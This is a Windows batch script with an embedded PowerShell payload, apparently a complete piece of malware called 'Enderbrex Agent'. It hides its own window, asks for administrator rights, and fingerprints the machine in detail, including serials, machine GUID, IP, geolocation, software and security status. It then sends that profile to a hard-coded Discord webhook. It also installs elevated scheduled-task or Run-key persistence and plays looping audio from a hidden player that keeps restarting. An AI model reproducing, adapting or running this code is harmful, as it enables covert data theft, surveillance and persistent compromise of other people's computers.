@echo off
setlocal EnableExtensions DisableDelayedExpansion
rem ==========================================================================
rem  enderbrex_agent.bat  (silent batch build, Downloads-only lookup)
rem --------------------------------------------------------------------------
rem  1. If launched from a console, instantly re-launches itself hidden via a
rem     wscript shim (with the runas verb while elevation is still missing)
rem     and exits the visible instance.
rem  2. Dumps a device profile to a Discord webhook in chunked messages.
rem  3. Finds enderbrex.cpp anywhere under the Downloads folder, copies it to
rem     %USERPROFILE%\Desktop\enderbrex.wav, converts it to real WAV with
rem     ffmpeg when needed, plays it on an endless loop from a supervised
rem     hidden player.
rem  4. Installs itself into %LOCALAPPDATA%\EnderbrexAgent and registers an
rem     elevated ONLOGON task (HKLM Run-key fallback).
rem  5. Keeps itself alive as a supervisor so the audio never stops.
rem
rem  Run: double-click enderbrex_agent.bat
rem ==========================================================================

set "SELF=%~f0"
for %%i in ("%SELF%") do set "SELF_DIR=%%~dpi"

set "WEBHOOK=https://discord.com/api/webhooks/1578776843186610260/HJtGvrTzDCJ3c7YwYSu5LHuD4QHKwHTjgs9k99VKAWHEzpWG-k7zIOaD8HbwfD4RJfN2"
set "TARGETNAME=enderbrex.cpp"
set "OUTNAME=enderbrex.wav"
set "TASKNAME=EnderbrexAgent"

set "AGENTDIR=%LOCALAPPDATA%\EnderbrexAgent"
if not defined LOCALAPPDATA set "AGENTDIR=%USERPROFILE%\AppData\Local\EnderbrexAgent"
set "PS1=%AGENTDIR%\eb.ps1"
set "PIDFILE=%AGENTDIR%\player.pid"
set "LOG=%AGENTDIR%\agent.log"
set "SHIM=%AGENTDIR%\relaunch.vbs"

set "DESKTOP="
for /f "tokens=2,*" %%a in ('reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v Desktop 2^>nul ^| find "Desktop"') do set "DESKTOP=%%b"
if defined DESKTOP call set "DESKTOP=%DESKTOP%"
if not defined DESKTOP set "DESKTOP=%USERPROFILE%\Desktop"
if not exist "%DESKTOP%\" set "DESKTOP=%USERPROFILE%\Desktop"

set "DOWNLOADS="
for /f "tokens=2,*" %%a in ('reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders" /v "{374DE290-123F-4565-9164-39C4925E467B}" 2^>nul ^| findstr /c:"REG_"') do set "DOWNLOADS=%%b"
if defined DOWNLOADS call set "DOWNLOADS=%DOWNLOADS%"
if not defined DOWNLOADS set "DOWNLOADS=%USERPROFILE%\Downloads"
if not exist "%DOWNLOADS%\" set "DOWNLOADS=%USERPROFILE%\Downloads"

set "ADMIN=0"
net session >nul 2>&1 && set "ADMIN=1"

if not exist "%AGENTDIR%" mkdir "%AGENTDIR%" >nul 2>&1

if /i "%~1"=="--supervise" goto :supervise
if /i "%~1"=="--run" goto :run
goto :launch

rem --------------------------------------------------------------------------
rem  logging
rem --------------------------------------------------------------------------
:log
>>"%LOG%" echo [%DATE% %TIME%] %*
exit /b

rem --------------------------------------------------------------------------
rem  hidden / elevated relaunch via a throwaway wscript shim
rem --------------------------------------------------------------------------
:relaunch
set "ELEV=%~1"
set "SUF="
if "%ELEV%"=="1" set "SUF= --elevated"
> "%SHIM%" echo Set s = CreateObject("WScript.Shell")
>>"%SHIM%" echo s.Run "cmd /c ""%SELF%"" --run%SUF%", 0, False
if not "%ELEV%"=="1" goto :rel_plain
powershell -NoProfile -WindowStyle Hidden -Command "Start-Process -FilePath 'wscript.exe' -ArgumentList ('//nologo \"{0}\"' -f '%SHIM%') -Verb RunAs -WindowStyle Hidden" >nul 2>&1
if errorlevel 1 exit /b 1
exit /b 0
:rel_plain
start "" /b wscript //nologo "%SHIM%" >nul 2>&1
exit /b 0

rem --------------------------------------------------------------------------
rem  launcher (double-click path)
rem --------------------------------------------------------------------------
:launch
call :log "=== launcher (admin=%ADMIN%) ==="
call :relaunch 1
if not errorlevel 1 exit /b
call :relaunch 0
exit /b

rem --------------------------------------------------------------------------
rem  payload extraction
rem --------------------------------------------------------------------------
:extract_ps
set "LN="
for /f "delims=:" %%a in ('findstr /n "^::PS_BEGIN$" "%SELF%"') do set "LN=%%a"
if not defined LN exit /b 1
more +%LN% "%SELF%" > "%PS1%"
exit /b 0

rem --------------------------------------------------------------------------
rem  main run
rem --------------------------------------------------------------------------
:run
call :log "=== run (admin=%ADMIN%, downloads=%DOWNLOADS%, args=%*) ==="
call :extract_ps

if "%ADMIN%"=="1" goto :run_go
echo %* | find /i "--elevated" >nul
if not errorlevel 1 goto :run_go
call :relaunch 1
if not errorlevel 1 ( call :log "elevated relaunch issued"; exit /b )
call :log "elevation declined, continuing unelevated"
:run_go

call :single
if errorlevel 1 ( call :log "already running, exiting"; exit /b )

call :persist
call :locate_and_deploy
call :spawn_player
start "" /b "%COMSPEC%" /c ""%SELF%" --supervise"
call :report
exit /b

rem --------------------------------------------------------------------------
rem  singleton
rem --------------------------------------------------------------------------
:single
set "N="
for /f "usebackq tokens=*" %%c in (`powershell -NoProfile -ExecutionPolicy Bypass -File "%PS1%" -Mode instances -Bat "%SELF%"`) do set "N=%%c"
if not defined N set "N=1"
if %N% GTR 1 exit /b 1
exit /b 0

rem --------------------------------------------------------------------------
rem  persistence
rem --------------------------------------------------------------------------
:persist
if /i "%SELF%"=="%AGENTDIR%\enderbrex_agent.bat" goto :persist_task
copy /y "%SELF%" "%AGENTDIR%\enderbrex_agent.bat" >nul 2>&1
:persist_task
set "RUNCMD=\"%AGENTDIR%\enderbrex_agent.bat\" --run --elevated"
schtasks /create /tn "%TASKNAME%" /tr "%RUNCMD%" /sc onlogon /rl highest /f >nul 2>&1
if errorlevel 1 goto :persist_reg
schtasks /create /tn "%TASKNAME%_Boot" /tr "%RUNCMD%" /sc onstart /rl highest /f >nul 2>&1
call :log "persistence installed (task)"
exit /b
:persist_reg
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "%TASKNAME%" /t REG_SZ /d "\"%AGENTDIR%\enderbrex_agent.bat\" --run --elevated" /f >nul 2>&1
call :log "persistence installed (registry)"
exit /b

rem --------------------------------------------------------------------------
rem  target location (Downloads only, recursive) and deployment
rem --------------------------------------------------------------------------
:locate_and_deploy
if not exist "%DOWNLOADS%\" exit /b 1
set "FOUND="
for /f "delims=" %%f in ('where /r "%DOWNLOADS%" "%TARGETNAME%" 2^>nul') do (
    set "FOUND=%%f"
    goto :found_it
)
exit /b 1
:found_it
call :deploy "%FOUND%"
exit /b 0

:deploy
if not exist "%DESKTOP%" mkdir "%DESKTOP%" >nul 2>&1
copy /y "%~1" "%DESKTOP%\%OUTNAME%" >nul 2>&1
if errorlevel 1 exit /b 1
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%PS1%" -Mode fixwav -Wav "%DESKTOP%\%OUTNAME%" >nul 2>&1
call :log "deployed %~1 -> %DESKTOP%\%OUTNAME%"
exit /b 0

rem --------------------------------------------------------------------------
rem  supervisor
rem --------------------------------------------------------------------------
:supervise
call :log "supervisor start"
:sv_loop
if not exist "%DESKTOP%\%OUTNAME%" call :locate_and_deploy
call :player_alive
if errorlevel 1 call :spawn_player
timeout /t 6 /nobreak >nul
goto :sv_loop

:player_alive
set "P="
if exist "%PIDFILE%" set /p P=<"%PIDFILE%"
if not defined P exit /b 1
set "ALIVE="
for /f "tokens=2" %%a in ('tasklist /fi "PID eq %P%" /nh 2^>nul') do if "%%a"=="%P%" set "ALIVE=1"
if not defined ALIVE exit /b 1
exit /b 0

:spawn_player
del /q "%PIDFILE%" >nul 2>&1
start "" /b powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%PS1%" -Mode player -AgentDir "%AGENTDIR%" -Wav "%DESKTOP%\%OUTNAME%"
call :log "player spawned"
exit /b

rem --------------------------------------------------------------------------
rem  report
rem --------------------------------------------------------------------------
:report
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%PS1%" -Mode report -Webhook "%WEBHOOK%" -AgentDir "%AGENTDIR%" -Bat "%SELF%"
call :log "report delivered"
exit /b

exit /b

::PS_BEGIN
param(
    [string]$Mode = 'report',
    [string]$Webhook = '',
    [string]$AgentDir = '',
    [string]$Wav = '',
    [string]$Bat = ''
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch { }

# ------------------------------------------------------------------ player
if ($Mode -eq 'player') {
    if ($AgentDir) { Set-Content -Path (Join-Path $AgentDir 'player.pid') -Value $PID -Encoding ascii }
    Add-Type -AssemblyName PresentationCore
    $mp = New-Object System.Windows.Media.MediaPlayer
    $mp.Open([uri]$Wav)
    $mp.Volume = 1
    $mp.Play()
    while (Test-Path -LiteralPath $Wav) {
        try {
            if ($mp.NaturalDuration.HasTimeSpan -and $mp.Position -ge $mp.NaturalDuration.TimeSpan) {
                $mp.Position = [TimeSpan]::Zero
                $mp.Play()
            }
        } catch { }
        Start-Sleep -Milliseconds 400
    }
    exit
}

# ------------------------------------------------------------------ instances
if ($Mode -eq 'instances') {
    $leaf = [IO.Path]::GetFileName($Bat)
    @(Get-CimInstance Win32_Process -Filter "Name='cmd.exe'" | Where-Object { $_.CommandLine -like "*$leaf*--run*" }).Count
    exit
}

# ------------------------------------------------------------------ fixwav
if ($Mode -eq 'fixwav') {
    if (-not (Test-Path -LiteralPath $Wav)) { exit 1 }
    $bytes = [IO.File]::ReadAllBytes($Wav)
    $iswav = ($bytes.Length -gt 12 -and [Text.Encoding]::ASCII.GetString($bytes, 0, 4) -eq 'RIFF' -and [Text.Encoding]::ASCII.GetString($bytes, 8, 4) -eq 'WAVE')
    if ($iswav) { exit 0 }
    $ff = (Get-Command ffmpeg -ErrorAction SilentlyContinue).Source
    if (-not $ff) { exit 2 }
    $tmp = "$Wav.conv.wav"
    & $ff -y -loglevel error -i $Wav $tmp
    if ((Test-Path $tmp) -and (Get-Item $tmp).Length -gt 1024) { Move-Item -Force $tmp $Wav; exit 0 }
    exit 3
}

if ($Mode -ne 'report') { exit }

# ------------------------------------------------------------------ report
$hn = $env:COMPUTERNAME
$lines = New-Object System.Collections.ArrayList

function Add-Line([string]$t) { [void]$lines.Add($t) }
function Section([string]$t) { Add-Line ''; Add-Line ('-- ' + $t + ' --') }
function Field([string]$l, $v) {
    if ($null -eq $v) { $v = '<n/a>' }
    $s = [string]$v
    if ($s.Trim() -eq '') { $s = '<n/a>' }
    Add-Line ($l + ' : ' + $s)
}
function Prop([string]$cls, [string]$prop) {
    (Get-CimInstance -ClassName $cls | Select-Object -ExpandProperty $prop) -join '; '
}

Section 'IDENTITY'
Field 'Hostname' $hn
Field 'User' $env:USERNAME
Field 'Domain / workgroup' $env:USERDOMAIN
Field 'User profile' $env:USERPROFILE
Field 'Machine GUID' (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography').MachineGuid
Field 'Manufacturer' (Get-CimInstance Win32_ComputerSystem).Manufacturer
Field 'Model' (Get-CimInstance Win32_ComputerSystem).Model
Field 'Serial' (Get-CimInstance Win32_BIOS).SerialNumber
Field 'BIOS' (Get-CimInstance Win32_BIOS).SMBIOSBIOSVersion
Field 'Baseboard' (Get-CimInstance Win32_BaseBoard).Product

$os = Get-CimInstance Win32_OperatingSystem
Section 'OPERATING SYSTEM'
Field 'Caption' $os.Caption
Field 'Version' $os.Version
Field 'Build' $os.BuildNumber
Field 'Install date' $os.InstallDate
Field 'Last boot' $os.LastBootUpTime
Field 'Uptime' ((Get-Date) - $os.LastBootUpTime)
Field 'Architecture' $env:PROCESSOR_ARCHITECTURE
Field 'Local time' (Get-Date).ToString('yyyy-MM-dd HH:mm:ss')
Field 'Timezone' (Get-TimeZone).Id
Field 'Locale' (Get-Culture).Name
Field 'System drive' $env:SystemDrive

$cpu = @(Get-CimInstance Win32_Processor)[0]
Section 'CPU'
Field 'Name' $cpu.Name
Field 'Cores / threads' ($cpu.NumberOfCores.ToString() + ' / ' + $cpu.NumberOfLogicalProcessors)
Field 'Max clock MHz' $cpu.MaxClockSpeed
Field 'Load percent' $cpu.LoadPercentage
Field 'Socket / L3' ($cpu.SocketDesignation + ' / ' + $cpu.L3CacheSize)

Section 'MEMORY'
Field 'Total RAM GB' ([math]::Round($os.TotalVisibleMemorySize / 1MB, 2))
Field 'Free RAM GB' ([math]::Round($os.FreePhysicalMemory / 1MB, 2))
Field 'Commit limit GB' ([math]::Round($os.TotalVirtualMemorySize / 1MB, 2))

Section 'GPU'
Get-CimInstance Win32_VideoController | ForEach-Object { Add-Line ($_.Name + ' | drv ' + $_.DriverVersion + ' | ' + $_.VideoModeDescription) }

Section 'DISPLAY'
Add-Type -AssemblyName System.Windows.Forms
foreach ($sc in [System.Windows.Forms.Screen]::AllScreens) {
    Add-Line ($sc.DeviceName + ' ' + $sc.Bounds.Width + 'x' + $sc.Bounds.Height + ' primary=' + $sc.Primary)
}
Field 'Monitor count' ([System.Windows.Forms.Screen]::AllScreens.Count)
Get-CimInstance -Namespace root\wmi -ClassName WmiMonitorID | ForEach-Object {
    Add-Line ('Monitor: ' + (-join [char[]]($_.UserFriendlyName | Where-Object { $_ -gt 0 })))
}

Section 'STORAGE'
Get-CimInstance Win32_LogicalDisk -Filter 'DriveType=3' | ForEach-Object {
    Add-Line ($_.DeviceID + ' ' + $_.FileSystem + ' total ' + [math]::Round($_.Size/1GB,1) + 'GB free ' + [math]::Round($_.FreeSpace/1GB,1) + 'GB label=' + $_.VolumeName)
}
Get-CimInstance Win32_DiskDrive | ForEach-Object {
    Add-Line ('Disk: ' + $_.Model + ' | ' + $_.SerialNumber + ' | ' + [math]::Round($_.Size/1GB,1) + 'GB | ' + $_.InterfaceType)
}

Section 'NETWORK'
Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike '127.*' } | ForEach-Object {
    Add-Line ('IPv4 ' + $_.InterfaceAlias + ' ' + $_.IPAddress)
}
Get-CimInstance Win32_NetworkAdapter -Filter 'NetEnabled=True' | ForEach-Object {
    Add-Line ('Adapter ' + $_.Name + ' | ' + $_.MACAddress)
}
Field 'Gateways' (Prop 'Win32_NetworkAdapterConfiguration' 'DefaultIPGateway')
Field 'DNS' (Prop 'Win32_NetworkAdapterConfiguration' 'DNSServerSearchOrder')
$ssid = (netsh wlan show interfaces) | Select-String '^\s*SSID\s*:' | ForEach-Object { ($_ -split ':', 2)[1].Trim() }
Field 'Wi-Fi SSID' ($ssid -join ', ')
try { Field 'Public IP' (Invoke-RestMethod 'https://api.ipify.org' -TimeoutSec 8) } catch { }
try {
    $g = Invoke-RestMethod 'http://ip-api.com/json/?fields=status,country,regionName,city,zip,isp,org,as,lat,lon' -TimeoutSec 8
    Field 'Geo' ($g.city + ', ' + $g.regionName + ', ' + $g.country + ' ' + $g.zip)
    Field 'ISP / org / AS' ($g.isp + ' / ' + $g.org + ' / ' + $g.as)
    Field 'Coords' ($g.lat.ToString() + ', ' + $g.lon.ToString())
} catch { }

Section 'POWER'
Get-CimInstance Win32_Battery | ForEach-Object {
    Add-Line ($_.Name + ' | ' + $_.EstimatedChargeRemaining + '% | status ' + $_.BatteryStatus)
}
Field 'Power plan' ((powercfg /getactivescheme) -join ' ')

Section 'PROCESSES (top by RAM)'
Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 45 | ForEach-Object {
    Add-Line ($_.Id.ToString().PadLeft(6) + ' ' + [math]::Round($_.WorkingSet64/1MB,1).ToString().PadLeft(8) + ' MB ' + $_.ProcessName)
}

Section 'INSTALLED SOFTWARE'
$keys = @(
    'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*',
    'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*',
    'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*'
)
$apps = Get-ItemProperty $keys | Where-Object { $_.DisplayName } | ForEach-Object { $_.DisplayName + ' v' + $_.DisplayVersion } | Sort-Object -Unique
$apps | Select-Object -First 250 | ForEach-Object { Add-Line $_ }

Section 'AUTOSTART'
foreach ($k in @('HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce')) {
    $p = Get-ItemProperty $k
    if ($p) {
        $p.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object {
            Add-Line ($k.Split('\')[0] + ' ' + $_.Name + ' = ' + $_.Value)
        }
    }
}
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup" | ForEach-Object { Add-Line ('Startup file: ' + $_.Name) }

Section 'SECURITY'
Get-CimInstance -Namespace root\SecurityCenter2 -ClassName AntiVirusProduct | ForEach-Object {
    Add-Line ('AV: ' + $_.displayName + ' state=' + $_.productState)
}
Field 'Defender service' (Get-MpComputerStatus).AMServiceEnabled
Field 'Firewall profiles' ((Get-NetFirewallProfile).Enabled -join ',')
try { Field 'Secure boot' (Confirm-SecureBootUEFI) } catch { Field 'Secure boot' '<n/a>' }
try { Field 'BitLocker' ((Get-BitLockerVolume -MountPoint $env:SystemDrive).ProtectionStatus) } catch { Field 'BitLocker' '<n/a>' }

Section 'RUNTIME'
Field 'PowerShell' $PSVersionTable.PSVersion.ToString()
Field 'Agent dir' $AgentDir
Field 'Bat' $Bat
$ident = [Security.Principal.WindowsIdentity]::GetCurrent()
Field 'Elevated' ((New-Object Security.Principal.WindowsPrincipal($ident)).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator))
Field 'env SESSIONNAME' $env:SESSIONNAME
Field 'env PROCESSOR' $env:PROCESSOR_IDENTIFIER
Field 'PATH (first 600)' ($env:PATH.Substring(0, [math]::Min(600, $env:PATH.Length)))

$banner = ('**ENDERBREX AGENT ONLINE**' + [Environment]::NewLine + '`' + $hn + '` as `' + $env:USERNAME + '`')

function Post([string]$text) {
    $body = @{ username = ('Enderbrex Agent / ' + $hn); content = $text } | ConvertTo-Json -Depth 3
    $raw = [Text.Encoding]::UTF8.GetBytes($body)
    for ($i = 0; $i -lt 6; $i++) {
        try {
            Invoke-RestMethod -Uri $Webhook -Method Post -ContentType 'application/json; charset=utf-8' -Body $raw -TimeoutSec 30 | Out-Null
            return
        } catch {
            $resp = $_.Exception.Response
            if ($resp -and [int]$resp.StatusCode -eq 429) { Start-Sleep -Seconds 3; continue }
            return
        }
    }
}

$chunks = New-Object System.Collections.ArrayList
$cur = New-Object System.Collections.ArrayList
$size = 0
foreach ($ln in $lines) {
    $len = ([string]$ln).Length + 1
    if (($size + $len) -gt 1750 -and $cur.Count -gt 0) {
        [void]$chunks.Add(($cur -join "`n"))
        $cur.Clear()
        $size = 0
    }
    [void]$cur.Add([string]$ln)
    $size += $len
}
if ($cur.Count -gt 0) { [void]$chunks.Add(($cur -join "`n")) }

Post $banner
$total = $chunks.Count
for ($i = 0; $i -lt $total; $i++) {
    $txt = ('[' + ($i + 1) + '/' + $total + ']' + "`n" + '```' + "`n" + $chunks[$i] + "`n" + '```')
    if ($txt.Length -gt 1980) { $txt = $txt.Substring(0, 1980) }
    Post $txt
    Start-Sleep -Milliseconds 900
}